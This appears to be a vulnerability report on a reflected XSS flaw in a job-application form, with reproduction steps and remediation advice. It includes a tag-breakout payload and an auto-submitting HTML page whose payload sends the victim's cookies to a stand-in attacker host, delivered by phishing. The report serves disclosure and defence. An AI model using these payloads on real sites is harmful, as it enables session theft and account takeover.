## Title
Unauthenticated Reflected XSS in Apply Form via `</p>` Context Breakout Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the apply form at `https://apply.pwnedbox.site/`. User input is submitted via a POST request and reflected into a `<p>` element in the HTTP response without context-aware output encoding. A crafted `</p>` breakout combined with a mixed-case `<Img>` tag and `onerror` handler executes arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://apply.pwnedbox.site/`

## Payload Used
```
    cybrnoob'"<></p><Img Src=x onerror=alert(1)>
```
## POC / Steps to Reproduce
1. Interact with the text box at `https://apply.pwnedbox.site/` and observe that the data is sent by a `POST` request indicate of the URL not containing any parameters.
    <img width="960" height="540" alt="SCR-20261130-bdmg" src="https://github.com/user-attachments/assets/6df6f1e2-c6c8-493d-a068-390fca268a44" />

2. Escape the current `<p>` tag and inject the parameter to see if it is executed and reflected in the source code.
    <img width="960" height="540" alt="SCR-20261130-bdlf" src="https://github.com/user-attachments/assets/b20011dc-21c7-405d-a820-e00b062bcd27" />
    <img width="960" height="540" alt="SCR-20261130-bdsi" src="https://github.com/user-attachments/assets/69ef909d-cd8a-4919-b7ed-eac2c5c56880" />
  - Here it can be seen that the XSS payload is reflected (self) in the source code.

3. Because the input is submitted via POST, the payload cannot be delivered as a simple link. A crafted HTML page that auto-submits a form to the endpoint is used to trigger the payload when a victim opens the page.
   ```
    <html>
    <body onload="document.forms[0].submit()">
      <form action="https://apply.pwnedbox.site/" method="POST">
        <input name="FIELD_NAME" value="cybrnoob'&quot;<>&lt;/p&gt;&lt;Img Src=x onerror=&#102;etch('https://attacker.tld/steal?c='+document.cookie)&gt;" />
      </form>
    </body>
    </html>
   ```
4. Send the crafted page to a victim via phishing or social engineering; when the victim opens it, the form auto-submits, and the payload executes in the `apply.pwnedbox.site` origin without any further interaction.
   
## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
